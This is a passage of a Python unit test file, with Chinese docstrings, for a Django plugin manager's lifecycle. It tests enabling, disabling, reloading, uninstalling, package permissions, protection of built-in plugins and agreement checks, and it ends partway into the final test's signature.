    def test_disable_plugin(self):
        """禁用插件应更新状态并通知节点卸载。"""
        mock_plugin = self._make_plugin_instance('p1')
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        self.manager._loader.get_loaded_plugin = MagicMock(return_value={'manifest': {}})
        self.manager._notify_nodes_plugin_uninstall = MagicMock()
        self.manager._update_plugin_status = MagicMock()
        self.manager.disable_plugin('p1')
        self.manager._update_plugin_status.assert_called_once_with('p1', 'disabled')
        self.manager._notify_nodes_plugin_uninstall.assert_called_once_with('p1')

    def test_disable_plugin_sandbox_disabled(self):
        """禁用沙箱插件时应调用 on_disable 并通知节点。"""
        mock_plugin = self._make_plugin_instance('p1')
        mock_plugin.context.sandbox_disabled = True
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        self.manager._loader.get_loaded_plugin = MagicMock(
            return_value={'manifest': {'disable_sandbox': True}}
        )
        self.manager._notify_nodes_plugin_uninstall = MagicMock()
        self.manager._update_plugin_status = MagicMock()
        self.manager.disable_plugin('p1')
        mock_plugin.on_disable.assert_called_once()
        self.manager._notify_nodes_plugin_uninstall.assert_called_once_with('p1')

    def test_disable_plugin_not_loaded(self):
        """未加载插件禁用时只更新状态并通知节点。"""
        self.manager._registry.get_plugin = MagicMock(return_value=None)
        self.manager._loader.get_loaded_plugin = MagicMock(return_value=None)
        self.manager._notify_nodes_plugin_uninstall = MagicMock()
        self.manager._update_plugin_status = MagicMock()
        self.manager.disable_plugin('p1')
        self.manager._update_plugin_status.assert_called_once_with('p1', 'disabled')
        self.manager._notify_nodes_plugin_uninstall.assert_called_once_with('p1')

    @patch('src.apps.plugin.core.manager.default_plugin_rpc.uninstall_bundle')
    def test_disable_plugin_notifies_nodes_to_uninstall_runtime(self, mock_uninstall):
        """禁用含节点 bundle 的插件应通知全部在线节点卸载。"""
        self.create_plugin(
            name='p1',
            status='disabled',
            manifest={'node_bundle': {'path': 'node'}},
        )
        self.manager._get_online_nodes = MagicMock(return_value=['node-1', 'node-2'])

        self.manager._notify_nodes_plugin_uninstall('p1')

        self.assertEqual(mock_uninstall.call_count, 2)
        self.assertEqual(
            [call.args[0] for call in mock_uninstall.call_args_list],
            ['node-1', 'node-2'],
        )
        self.assertTrue(
            all(call.kwargs.get('plugin_id') == 'p1' for call in mock_uninstall.call_args_list)
        )

    @patch('src.apps.plugin.core.manager.default_plugin_rpc.uninstall_bundle')
    def test_disable_panel_only_plugin_does_not_contact_nodes(self, mock_uninstall):
        """仅面板插件禁用时不得联系节点。"""
        self.create_plugin(name='panel-only', status='disabled', manifest={})
        self.manager._get_online_nodes = MagicMock(return_value=['node-1'])

        self.manager._notify_nodes_plugin_uninstall('panel-only')

        mock_uninstall.assert_not_called()

    @patch('src.apps.plugin.core.manager.PluginManager._send_plugin_uninstall_to_node')
    def test_sync_disabled_plugins_for_node_unloads_non_enabled_runtime(self, mock_send):
        """节点同步应只卸载非启用状态的插件运行时。"""
        Plugin.objects.create(
            name='disabled-plugin',
            version='1.0.0',
            directory_name='disabled-plugin',
            status='disabled',
            manifest={'node_bundle': {'path': 'node'}},
        )
        Plugin.objects.create(
            name='disabled-panel-only',
            version='1.0.0',
            directory_name='disabled-panel-only',
            status='disabled',
            manifest={},
        )
        Plugin.objects.create(
            name='error-plugin',
            version='1.0.0',
            directory_name='error-plugin',
            status='enabled',
            error_message='load failed',
        )
        Plugin.objects.create(
            name='enabled-plugin',
            version='1.0.0',
            directory_name='enabled-plugin',
            status='enabled',
        )

        self.manager.sync_disabled_plugins_for_node('node-1')

        mock_send.assert_any_call('node-1', 'disabled-plugin')
        self.assertNotIn(
            ('node-1', 'enabled-plugin'),
            [call.args for call in mock_send.call_args_list],
        )
        self.assertNotIn(
            ('node-1', 'error-plugin'),
            [call.args for call in mock_send.call_args_list],
        )
        self.assertNotIn(
            ('node-1', 'disabled-panel-only'),
            [call.args for call in mock_send.call_args_list],
        )

    @patch('src.apps.plugin.core.manager.Log.warning')
    def test_reconciliation_uninstall_ack_without_request_is_silent(self, mock_warning):
        """无请求 ID 的卸载回执应静默处理不告警。"""
        self.manager.handle_uninstall_result(
            'disabled-plugin',
            'node-1',
            True,
            request_id=None,
        )

        mock_warning.assert_not_called()

    @patch('src.util.redis_client.get_redis_client')
    def test_iter_uninstall_cache_keys_uses_raw_redis_scan(self, mock_get_redis_client):
        """卸载缓存键遍历应走原生 Redis scan。"""
        from django.core.cache import cache

        logical_key = f'{CACHE_KEY_PLUGIN_UNINSTALL}_plugin-a'
        redis_client = mock_get_redis_client.return_value
        redis_client.scan_iter.return_value = [cache.make_key(logical_key).encode()]
        with self.manager._uninstall_lock:
            self.manager._uninstall_cache_keys.clear()

        keys = self.manager._iter_uninstall_cache_keys()

        self.assertEqual(keys, [logical_key])
        redis_client.scan_iter.assert_called_once_with(
            match=cache.make_key(f'{CACHE_KEY_PLUGIN_UNINSTALL}_*'),
            count=100,
        )

    @patch('src.apps.plugin.core.manager.plugin_manager.sync_disabled_plugins_for_node')
    @patch('src.apps.plugin.core.manager.plugin_manager.sync_enabled_node_plugins_for_node')
    def test_sync_plugin_runtime_state_runs_sync_orm_from_async_context(
        self,
        mock_sync_enabled,
        mock_sync_disabled,
    ):
        """节点上线后应从异步上下文安全执行同步 ORM 调用。"""
        from src.apps.node_manager.models import Node
        from src.apps.node_manager.workers.gateway_presence_handlers import handle_node_online

        node = Node.objects.create(
            name='plugin-sync-online',
            token_hash='h1',
            token_salt='s1',
            safe_flags={'load_plugins': True},
        )
        with self.captureOnCommitCallbacks(execute=True):
            handle_node_online(str(node.uuid), {'node_uuid': str(node.uuid), 'remote_addr': '10.0.0.1'})

        mock_sync_enabled.assert_called_once_with(str(node.uuid))
        mock_sync_disabled.assert_called_once_with(str(node.uuid))

    @patch('src.apps.plugin.core.manager.plugin_manager.sync_disabled_plugins_for_node')
    @patch('src.apps.plugin.core.manager.plugin_manager.sync_enabled_node_plugins_for_node')
    def test_sync_plugin_runtime_state_skips_node_with_plugin_runtime_disabled(
        self,
        mock_sync_enabled,
        mock_sync_disabled,
    ):
        """未开启插件运行时的节点应跳过同步。"""
        from src.apps.node_manager.workers.gateway_presence_handlers import handle_node_online

        with self.captureOnCommitCallbacks(execute=True):
            handle_node_online('00000000-0000-0000-0000-000000000999', {})

        mock_sync_enabled.assert_not_called()
        mock_sync_disabled.assert_not_called()

    def test_unload_plugin(self):
        """卸载插件应校验依赖、清理注册表并更新状态。"""
        mock_plugin = self._make_plugin_instance('p1')
        self.manager._loader.get_loaded_plugin = MagicMock(return_value={'manifest': {}})
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        self.manager._registry.unregister_plugin_screen_hooks = MagicMock()
        self.manager._assert_no_enabled_dependents = MagicMock()
        self.manager._loader.unload_plugin = MagicMock()
        self.manager._update_plugin_status = MagicMock()
        self.manager._register_dynamic_urls = MagicMock()
        self.manager.unload_plugin('p1')
        self.manager._assert_no_enabled_dependents.assert_called_once_with('p1')
        self.manager._loader.unload_plugin.assert_called_once()
        self.manager._update_plugin_status.assert_called_once_with('p1', 'disabled')

    def test_unload_plugin_sandbox_disabled(self):
        """卸载沙箱禁用插件时应调用 on_disable。"""
        self.manager._loader.get_loaded_plugin = MagicMock(
            return_value={'manifest': {'disable_sandbox': True}}
        )
        mock_plugin = self._make_plugin_instance('p1')
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        self.manager._registry.unregister_plugin_screen_hooks = MagicMock()
        self.manager._assert_no_enabled_dependents = MagicMock()
        self.manager._loader.unload_plugin = MagicMock()
        self.manager._update_plugin_status = MagicMock()
        self.manager._register_dynamic_urls = MagicMock()
        self.manager.unload_plugin('p1')
        mock_plugin.on_disable.assert_called_once()
        self.manager._assert_no_enabled_dependents.assert_called_once_with('p1')

    def test_reload_plugin(self):
        """重载插件应先卸载运行时再加载。"""
        self.manager._unload_runtime_plugin = MagicMock()
        self.manager.load_plugin = MagicMock(return_value=MagicMock())
        self.manager._loader.get_loaded_plugin = MagicMock(return_value={'manifest': {}})
        self.manager._get_manifest_for_plugin = MagicMock(return_value=None)
        self.manager.reload_plugin('p1')
        self.manager._unload_runtime_plugin.assert_called_once_with('p1')

    def test_hot_reload_preserves_enabled_database_intent(self):
        """热重载不得把数据库中的启用状态改写为禁用。"""
        db_plugin = self.create_plugin(
            name='p1',
            status='enabled',
            manifest={'id': 'p1', 'name': 'P1', 'version': '1.0.0'},
        )
        runtime_plugin = self._make_plugin_instance('p1')
        self.manager._get_manifest_for_plugin = MagicMock(return_value=(
            db_plugin.manifest,
            'p1',
            '/tmp/p1',
        ))
        self.manager._sync_manifest_to_db = MagicMock(return_value=db_plugin)
        self.manager._assert_dependencies_enabled = MagicMock()
        self.manager._ensure_required_dependencies_loaded = MagicMock()
        self.manager._assert_agreements_accepted = MagicMock()
        self.manager._assert_permissions_approved = MagicMock()
        self.manager._registry.get_plugin = MagicMock(return_value=runtime_plugin)
        self.manager._unload_runtime_plugin = MagicMock()
        self.manager.unload_plugin = MagicMock(
            side_effect=AssertionError('热重载不得写入 disabled 状态')
        )
        self.manager.load_plugin = MagicMock(return_value=runtime_plugin)
        self.manager.enable_plugin = MagicMock()
        self.manager._record_lifecycle_run = MagicMock(return_value=MagicMock())
        self.manager._finish_lifecycle_run = MagicMock()
        self.manager._create_install_snapshot = MagicMock()

        result = self.manager.reload_plugin('p1', operation='hot_reload')

        self.manager._create_install_snapshot.assert_not_called()
        self.assertIs(result, runtime_plugin)
        self.manager._unload_runtime_plugin.assert_called_once_with('p1')
        self.manager.unload_plugin.assert_not_called()
        db_plugin.refresh_from_db()
        self.assertEqual(db_plugin.status, 'enabled')

    def test_hot_reload_cleans_loader_instance_missing_from_registry(self) -> None:
        """主注册表缺失时仍清理加载器保存的运行实例。"""
        db_plugin = self.create_plugin(name='p1', status='enabled', manifest={'id': 'p1', 'name': 'P1', 'version': '1.0.0'})
        runtime_plugin = self._make_plugin_instance('p1')
        self.manager._get_manifest_for_plugin = MagicMock(return_value=(db_plugin.manifest, 'p1', '/tmp/p1'))
        self.manager._sync_manifest_to_db = MagicMock(return_value=db_plugin)
        self.manager._assert_dependencies_enabled = MagicMock()
        self.manager._ensure_required_dependencies_loaded = MagicMock()
        self.manager._assert_agreements_accepted = MagicMock()
        self.manager._assert_permissions_approved = MagicMock()
        self.manager._registry.get_plugin = MagicMock(return_value=None)
        self.manager._loader.get_loaded_plugin = MagicMock(return_value={'instance': runtime_plugin})
        self.manager._unload_runtime_plugin = MagicMock()
        self.manager.load_plugin = MagicMock(return_value=runtime_plugin)
        self.manager.enable_plugin = MagicMock()
        self.manager._record_lifecycle_run = MagicMock(return_value=MagicMock())
        self.manager._finish_lifecycle_run = MagicMock()
        self.manager._create_install_snapshot = MagicMock()
        self.assertIs(self.manager.reload_plugin('p1', operation='hot_reload'), runtime_plugin)
        self.manager._create_install_snapshot.assert_not_called()
        self.manager._unload_runtime_plugin.assert_called_once_with('p1')
        db_plugin.refresh_from_db()
        self.assertEqual(db_plugin.status, 'enabled')

    @patch('src.apps.plugin.core.manager._sync_manifest_definitions_if_possible')
    def test_enable_loaded_plugin_resyncs_hook_effective_definitions(self, sync_definitions):
        """启用已加载插件时应按生效 manifest 重新同步定义。"""
        raw_manifest = {
            'id': 'p1', 'name': 'P1', 'version': '1.0.0', 'permissions': [],
        }
        effective_manifest = {
            **raw_manifest,
            'audit_actions': [
                {'action': 'p1.changed', 'module': 'P1', 'name': 'p1.changed'},
            ],
        }
        db_plugin = self.create_plugin(
            name='p1', status='enabled', manifest=raw_manifest,
        )
        runtime_plugin = self._make_plugin_instance('p1')
        runtime_plugin.context.manifest = effective_manifest
        self.manager._get_manifest_for_plugin = MagicMock(return_value=(
            raw_manifest, 'p1', '/tmp/p1',
        ))
        self.manager._sync_manifest_to_db = MagicMock(return_value=db_plugin)
        self.manager._get_dependency_enable_plan = MagicMock(return_value=[])
        self.manager._assert_dependencies_enabled = MagicMock()
        self.manager._ensure_required_dependencies_loaded = MagicMock()
        self.manager._assert_agreements_accepted = MagicMock()
        self.manager._assert_permissions_approved = MagicMock()
        self.manager._registry.get_plugin = MagicMock(return_value=runtime_plugin)
        self.manager._update_plugin_status = MagicMock()
        self.manager._restore_enabled_dependents = MagicMock()
        self.manager._notify_nodes_plugin_sync = MagicMock()

        self.manager.enable_plugin('p1')

        sync_definitions.assert_called_once_with('p1', effective_manifest)

    def test_install_package_plugin_not_loaded(self):
        """插件未加载时安装包应报 ValueError。"""
        self.manager._registry.get_plugin = MagicMock(return_value=None)
        with self.assertRaises(ValueError):
            self.manager.install_package('p1', 'requests')

    def test_install_package_no_permission(self):
        """无安装权限时安装包应抛 PermissionError。"""
        mock_plugin = self._make_plugin_instance('p1')
        mock_plugin.context.has_permission.return_value = False
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        with self.assertRaises(PermissionError):
            self.manager.install_package('p1', 'requests')

    @patch('src.apps.plugin.core.manager.plugin_venv_manager')
    def test_install_package_success(self, mock_venv):
        """有权限时安装包应成功。"""
        mock_venv.install_package.return_value = (True, 'ok')
        mock_plugin = self._make_plugin_instance('p1', perms=['package.install'])
        mock_plugin.context.has_permission.return_value = True
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        result = self.manager.install_package('p1', 'requests')
        self.assertTrue(result['success'])

    def test_uninstall_package_no_permission(self):
        """无权限时卸载包应抛 PermissionError。"""
        mock_plugin = self._make_plugin_instance('p1')
        mock_plugin.context.has_permission.return_value = False
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        with self.assertRaises(PermissionError):
            self.manager.uninstall_package('p1', 'requests')

    def test_list_packages_not_loaded(self):
        """插件未加载时列包应报 ValueError。"""
        self.manager._registry.get_plugin = MagicMock(return_value=None)
        with self.assertRaises(ValueError):
            self.manager.list_packages('p1')

    @patch('src.apps.plugin.core.manager.plugin_venv_manager')
    def test_list_packages(self, mock_venv):
        """列包应返回插件虚拟环境中的已安装包。"""
        mock_venv.list_installed_packages.return_value = [{'name': 'requests'}]
        mock_plugin = self._make_plugin_instance('p1')
        self.manager._registry.get_plugin = MagicMock(return_value=mock_plugin)
        result = self.manager.list_packages('p1')
        self.assertEqual(len(result), 1)

    def test_delete_plugin_not_found(self):
        """删除不存在的插件应报 ValueError。"""
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            MockModel.objects.filter.return_value.first.return_value = None
            with self.assertRaises(ValueError):
                self.manager.delete_plugin('p1')

    def test_delete_plugin_already_uninstalling(self):
        """重复删除卸载中的插件应报 ValueError。"""
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            mock_db = MagicMock()
            mock_db.status = 'uninstalling'
            MockModel.objects.filter.return_value.first.return_value = mock_db
            with self.assertRaises(ValueError):
                self.manager.delete_plugin('p1')

    def test_delete_plugin_starts_uninstall(self):
        """删除插件应启动后台卸载任务并返回卸载中状态。"""
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            mock_db = MagicMock()
            mock_db.status = 'enabled'
            mock_db.is_builtin = False
            mock_db.directory_name = 'p1'
            MockModel.objects.filter.return_value.first.return_value = mock_db
            self.manager._get_online_nodes = MagicMock(return_value=[])
            self.manager._save_uninstall_task = MagicMock()
            with patch('threading.Thread') as MockThread:
                mock_thread = MagicMock()
                MockThread.return_value = mock_thread
                result = self.manager.delete_plugin('p1', cleanup_options={'registered_data': True})
                self.assertEqual(result['status'], 'uninstalling')
                self.assertEqual(result['cleanup_options']['registered_data'], True)
                self.manager._save_uninstall_task.assert_called_once_with(
                    'p1',
                    [],
                    previous_status='enabled',
                    cleanup_options={
                        'local_data': False,
                        'object_storage': False,
                        'registered_data': True,
                    },
                )
                mock_thread.start.assert_called_once()

    def test_delete_plugin_rejects_builtin_flag_row(self):
        """is_builtin=True 的行禁止卸载（守卫第一条件）。"""
        db_plugin = self.create_plugin(name='2fa-totp', status='enabled')
        db_plugin.is_builtin = True
        db_plugin.save(update_fields=['is_builtin'])
        with self.assertRaises(ValueError) as ctx:
            self.manager.delete_plugin('2fa-totp', cleanup_options={'registered_data': True})
        self.assertIn('内置插件', str(ctx.exception))

    def test_delete_plugin_rejects_builtin_directory_resolution(self):
        """DB 标记缺失时，目录名解析命中内置根同样拒绝卸载（守卫第二条件）。"""
        self.create_plugin(name='site_watch', status='enabled', directory_name='site_watch')
        with self.assertRaises(ValueError) as ctx:
            self.manager.delete_plugin('site_watch', cleanup_options={'registered_data': True})
        self.assertIn('内置插件', str(ctx.exception))

    def test_complete_uninstall_preserves_builtin_directory(self):
        """_complete_uninstall 对内置插件只清运行时产物，不删源码目录。"""
        db_plugin = self.create_plugin(name='site_watch', status='uninstalling')
        db_plugin.is_builtin = True
        db_plugin.save(update_fields=['is_builtin'])
        self.manager._registry.get_plugin = MagicMock(return_value=None)
        with patch('src.apps.plugin.core.manager.shutil.rmtree') as mock_rmtree:
            self.manager._complete_uninstall('site_watch', True)
        for call in mock_rmtree.call_args_list:
            self.assertNotIn(os.path.join('src', 'plugins'), str(call))

    def test_install_from_upload_rejects_builtin_plugin_id(self):
        """上传安装与内置插件重名时在写盘/写库前拒绝。"""
        import io
        import shutil
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        self.manager.get_plugins_dir = MagicMock(return_value=plugins_dir)
        self.manager._sync_manifest_to_db = MagicMock()
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w') as zf:
                zf.writestr('2fa-totp/plugin.yaml', (
                    'id: 2fa-totp\n'
                    'name: Fake TOTP\n'
                    'version: 9.9.9\n'
                    'api_version: 2\n'
                    'sdk_version: ^3.0\n'
                    'permissions: []\n'
                ))
            uploaded = SimpleUploadedFile('fake.zip', buf.getvalue(), content_type='application/zip')
            with self.assertRaises(ValueError) as ctx:
                self.manager.install_from_upload(uploaded)
            self.assertIn('内置插件', str(ctx.exception))
            self.manager._sync_manifest_to_db.assert_not_called()
            self.assertFalse(os.path.exists(os.path.join(plugins_dir, '2fa-totp')))
        finally:
            shutil.rmtree(plugins_dir, ignore_errors=True)

    def test_decorate_runtime_status_normalizes_group(self):
        """分组归一：内置保留声明、内置缺声明归 custom、外置强制 custom。"""
        builtin_row = self.create_plugin(name='builtin-grouped', status='enabled')
        builtin_row.is_builtin = True
        builtin_row.save(update_fields=['is_builtin'])
        self.assertEqual(
            self.manager._decorate_runtime_status({'id': 'builtin-grouped', 'group': 'ops'}, builtin_row)['group'],
            'ops',
        )
        self.assertEqual(
            self.manager._decorate_runtime_status({'id': 'builtin-grouped'}, builtin_row)['group'],
            'custom',
        )
        external_row = self.create_plugin(name='external-grouped', status='enabled')
        self.assertEqual(
            self.manager._decorate_runtime_status({'id': 'external-grouped', 'group': 'training'}, external_row)['group'],
            'custom',
        )

    def test_resolve_plugin_dir_prefers_builtin_on_name_conflict(self):
        """内外置同名时内置根优先解析。"""
        import shutil
        import tempfile
        external_root = tempfile.mkdtemp()
        os.makedirs(os.path.join(external_root, 'site_watch'), exist_ok=True)
        with open(os.path.join(external_root, 'site_watch', 'plugin.yaml'), 'w', encoding='utf-8') as fh:
            fh.write('id: site_watch\nname: shadow\nversion: 1.0.0\n')
        self.manager.get_plugins_dir = MagicMock(return_value=external_root)
        try:
            plugin_dir, is_builtin = self.manager.resolve_plugin_dir('site_watch')
            self.assertTrue(is_builtin)
            self.assertIn(os.path.join('src', 'plugins'), plugin_dir)
        finally:
            shutil.rmtree(external_root, ignore_errors=True)

    def test_collect_plugin_database_tables_stays_in_plugin_scope(self):
        """收集插件数据表时只允许插件命名空间内的表，拒绝宿主表名。"""
        from src.apps.plugin.core.database import PluginModelRegistry, normalize_plugin_table_name

        unsafe_model = type('UnsafeRuntimeModel', (), {
            '_meta': type('Meta', (), {'db_table': 'auth_user'})(),
        })
        safe_model = type('SafeRuntimeModel', (), {
            '_meta': type('Meta', (), {'db_table': normalize_plugin_table_name('p1', 'runtime_rows')})(),
        })
        db_plugin = MagicMock()
        db_plugin.manifest = {
            'database_models': [
                {'name': 'DeclaredRow', 'table': 'declared_rows', 'fields': {'title': 'str'}},
            ],
        }
        try:
            PluginModelRegistry.register('p1', 'UnsafeRuntimeModel', unsafe_model)
            PluginModelRegistry.register('p1', 'SafeRuntimeModel', safe_model)

            table_names = self.manager._collect_plugin_database_tables('p1', db_plugin)

            self.assertIn(normalize_plugin_table_name('p1', 'declared_rows'), table_names)
            self.assertIn(normalize_plugin_table_name('p1', 'runtime_rows'), table_names)
            self.assertNotIn('auth_user', table_names)
        finally:
            PluginModelRegistry.unregister_plugin('p1')

    def test_preserve_plugin_data_dir_moves_local_data(self):
        """卸载保留数据时应把插件本地数据目录迁移到保留目录。"""
        import shutil
        from django.test import override_settings

        base_dir = tempfile.mkdtemp()
        plugin_dir = tempfile.mkdtemp()
        data_dir = os.path.join(base_dir, 'data', 'plugin-data', 'p1')
        os.makedirs(data_dir, exist_ok=True)
        with open(os.path.join(data_dir, 'state.json'), 'w', encoding='utf-8') as handle:
            handle.write('{"ok": true}')
        try:
            with override_settings(DATA_DIR=os.path.join(base_dir, 'data')):
                result = self.manager._preserve_plugin_data_dir('p1')

            self.assertTrue(result['preserved'])
            self.assertFalse(os.path.exists(data_dir))
            self.assertTrue(os.path.exists(os.path.join(result['path'], 'state.json')))
            self.assertTrue(str(result['path']).startswith(os.path.join(base_dir, 'data', 'plugin-retained', 'p1')))
        finally:
            shutil.rmtree(base_dir, ignore_errors=True)
            shutil.rmtree(plugin_dir, ignore_errors=True)

    def test_find_plugin_directory_root(self):
        """解压根目录含 plugin.yaml 时直接返回该目录。"""
        with patch('os.path.isfile', return_value=True):
            result = self.manager._find_plugin_directory('/tmp/extract')
            self.assertEqual(result, '/tmp/extract')

    def test_find_plugin_directory_subdir(self):
        """plugin.yaml 位于子目录时应返回该子目录路径。"""
        def fake_isfile(path):
            """桩：仅插件子目录下的 plugin.yaml 视为存在。"""
            return path.endswith('myplugin/plugin.yaml')
        def fake_isdir(path):
            """桩：仅解压根与插件子目录视为目录。"""
            return path == '/tmp/extract' or path == '/tmp/extract/myplugin'
        def fake_listdir(path):
            """桩：解压根下只有 myplugin 一个条目。"""
            return ['myplugin'] if path == '/tmp/extract' else []
        with patch('os.path.isfile', side_effect=fake_isfile), \
             patch('os.path.isdir', side_effect=fake_isdir), \
             patch('os.listdir', side_effect=fake_listdir):
            result = self.manager._find_plugin_directory('/tmp/extract')
            self.assertEqual(result, '/tmp/extract/myplugin')

    def test_find_plugin_directory_not_found(self):
        """找不到 plugin.yaml 时应返回 None。"""
        with patch('os.path.isfile', return_value=False), \
             patch('os.path.isdir', return_value=True), \
             patch('os.listdir', return_value=['subdir']), \
             patch('os.path.join', side_effect=os.path.join):
            result = self.manager._find_plugin_directory('/tmp/extract')
            self.assertIsNone(result)

    def test_get_uninstall_progress(self):
        """卸载进度应从缓存读取。"""
        from django.core.cache import cache
        cache.set(f'{CACHE_KEY_PLUGIN_UNINSTALL}_p1', {'status': 'running'})
        result = self.manager.get_uninstall_progress('p1')
        self.assertEqual(result['status'], 'running')

    def test_get_uninstall_progress_none(self):
        """无卸载记录时应返回 None。"""
        result = self.manager.get_uninstall_progress('nonexistent')
        self.assertIsNone(result)

    def test_update_plugin_status(self):
        """更新插件状态应写库。"""
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            self.manager._update_plugin_status('p1', 'enabled')
            MockModel.objects.filter.assert_called_once()

    def test_mark_plugin_error(self):
        """标记插件错误应写库。"""
        with patch('src.apps.plugin.models.Plugin') as MockModel:
            self.manager._mark_plugin_error('dir1', 'some error')
            MockModel.objects.filter.assert_called_once()

    def test_mark_plugin_error_creates_disabled_record_when_manifest_failed_before_sync(self):
        """manifest 同步前失败应创建禁用记录。"""
        self.manager._mark_plugin_error('broken-dir', 'bad manifest')

        plugin = Plugin.objects.get(name='broken-dir')
        self.assertEqual(plugin.status, 'disabled')
        self.assertEqual(plugin.error_message, 'bad manifest')

    def test_sync_manifest_to_db_preserves_non_schema_error_until_load_succeeds(self):
        """非 schema 错误在加载成功前应保留。"""
        plugin = self.create_plugin(
            name='error-plugin',
            status='enabled',
            error_message='old failure',
        )
        manifest = {
            'id': plugin.name,
            'name': 'Error Plugin',
            'version': '1.0.0',
            'permissions': [],
        }

        self.manager._sync_manifest_to_db(manifest, plugin.name)

        plugin.refresh_from_db()
        self.assertEqual(plugin.status, 'enabled')
        self.assertEqual(plugin.error_message, 'old failure')

    def test_sync_manifest_to_db_clears_repaired_schema_error(self):
        """schema 错误修复后应清除错误信息。"""
        plugin = self.create_plugin(
            name='error-plugin',
            status='enabled',
            error_message='no such column: plugin.accepted_agreements',
        )
        manifest = {
            'id': plugin.name,
            'name': 'Error Plugin',
            'version': '1.0.0',
            'permissions': [],
        }

        self.manager._sync_manifest_to_db(manifest, plugin.name)

        plugin.refresh_from_db()
        self.assertEqual(plugin.status, 'enabled')
        self.assertEqual(plugin.error_message, '')

    def test_assert_agreements_accepted_blocks_required_unaccepted_agreement(self):
        """未接受的必要协议应阻止加载。"""
        from src.apps.plugin.core.manager import PluginAgreementRequiredError

        manifest = {
            'id': 'contract-plugin',
            'agreements': [{
                'id': 'privacy',
                'title': 'Privacy',
                'content': 'Uses external service',
                'version': '1',
            }],
        }
        self.create_plugin(name='contract-plugin', manifest=manifest)

        with self.assertRaises(PluginAgreementRequiredError) as ctx:
            self.manager._assert_agreements_accepted('contract-plugin', manifest)

        self.assertEqual(ctx.exception.agreements[0]['id'], 'privacy')

    def test_assert_agreements_accepted_allows_matching_accepted_version(self):
        """版本匹配的已接受协议应放行。"""
        manifest = {
            'id': 'contract-plugin',
            'agreements': [{
                'id': 'privacy',
                'title': 'Privacy',
                'content': 'Uses external service',
                'version': '2',
            }],
        }
        self.create_plugin(
            name='contract-plugin',
            manifest=manifest,
            accepted_agreements={'privacy': '2'},
        )

        self.manager._assert_agreements_accepted('contract-plugin', manifest)

    def test_load_plugin_blocks_unaccepted_required_agreement(self):
        """加载插件应阻止未接受的必要协议。"""
        from src.apps.plugin.core.manager import PluginAgreementRequiredError

        manifest = {
            'id': 'contract-plugin',
            'name': 'Contract',
            'version': '1.0.0',
            'permissions': [],
            'agreements': [{
                'id': 'terms',
                'title': 'Terms',
                'content': 'Must accept before use',
            }],
        }
        self.manager.get_plugins_dir = MagicMock(return_value='/tmp/plugins')
        self.manager._loader.discover_plugins = MagicMock(return_value=['contract-plugin'])
        self.manager._loader.load_manifest = MagicMock(return_value=manifest)
        self.manager._sync_manifest_to_db = MagicMock(return_value=MagicMock(
            sandbox_confirmed=True,
            approved_permissions=[],
        ))
        self.manager._assert_dependencies_enabled = MagicMock()
        self.manager._ensure_required_dependencies_loaded = MagicMock()
        self.manager._assert_permissions_approved = MagicMock()
        self.manager._loader.load_plugin = MagicMock()

        with self.assertRaises(PluginAgreementRequiredError):
            self.manager.load_plugin('contract-plugin')

        self.manager._loader.load_plugin.assert_not_called()

    def test_install_plugin_registers_manifest_without_loading_runtime(self):
        """安装插件只登记 manifest 不加载运行时。"""
        manifest = {
            'id': 'contract-plugin',
            'name': 'Contract',
            'version': '1.0.0',
            'permissions': [],
        }
        self.manager.get_plugins_dir = MagicMock(return_value='/tmp/plugins')
        self.manager._loader.discover_plugins = MagicMock(return_value=['contract-plugin'])
        self.manager._loader.load_manifest = MagicMock(return_value=manifest)
        self.manager._sync_manifest_to_db = MagicMock(return_value=MagicMock(status='disabled'))
        self.manager._loader.load_plugin = MagicMock()
        self.manager._record_lifecycle_run = MagicMock()
        self.manager._finish_lifecycle_run = MagicMock()
        self.manager._clear_plugin_error = MagicMock()

        result = self.manager.install_plugin('contract-plugin')

        self.assertEqual(result['plugin_id'], 'contract-plugin')
        self.assertEqual(result['status'], 'disabled')
        self.manager._loader.load_plugin.assert_not_called()

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_upload_registers_manifest_without_loading_runtime(self, mock_plugins_dir):
        """上传安装只登记 manifest 不加载运行时。"""
        import io
        import shutil
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        mock_plugins_dir.return_value = plugins_dir
        self.manager._loader.load_plugin = MagicMock()
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w') as zf:
                zf.writestr('plain/plugin.yaml', (
                    'id: plain_plugin\n'
                    'name: Plain Plugin\n'
                    'version: 1.0.0\n'
                    'api_version: 2\n'
                    'sdk_version: ^3.0\n'
                    'permissions: []\n'
                ))
                zf.writestr('plain/backend/__init__.py', 'raise RuntimeError("backend imported during install")\n')
            uploaded = SimpleUploadedFile('plain.zip', buf.getvalue(), content_type='application/zip')

            result = self.manager.install_from_upload(uploaded, confirm_sandbox_disable=False)

            self.assertEqual(result['status'], 'success')
            self.assertEqual(result['plugin_id'], 'plain_plugin')
            self.manager._loader.load_plugin.assert_not_called()
            self.assertTrue(os.path.exists(os.path.join(plugins_dir, 'plain_plugin')))
        finally:
            shutil.rmtree(plugins_dir, ignore_errors=True)

    def test_validate_manifest_rejects_invalid_agreement(self):
        """缺少 content 的协议声明应被校验拒绝。"""
        from src.apps.plugin.core.loader import PluginLoader

        loader = PluginLoader()
        manifest = {
            'id': 'contract-plugin',
            'name': 'Contract',
            'version': '1.0.0',
            'permissions': [],
            'agreements': [{'id': 'terms', 'title': 'Terms'}],
        }

        with self.assertRaises(ValueError):
            loader._validate_manifest(manifest)

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir', return_value='/tmp/plugins')
    @patch('os.path.isdir', return_value=False)
    @patch('os.makedirs')
    def test_load_all_plugins_creates_dir(self, mock_makedirs, mock_isdir, mock_dir):
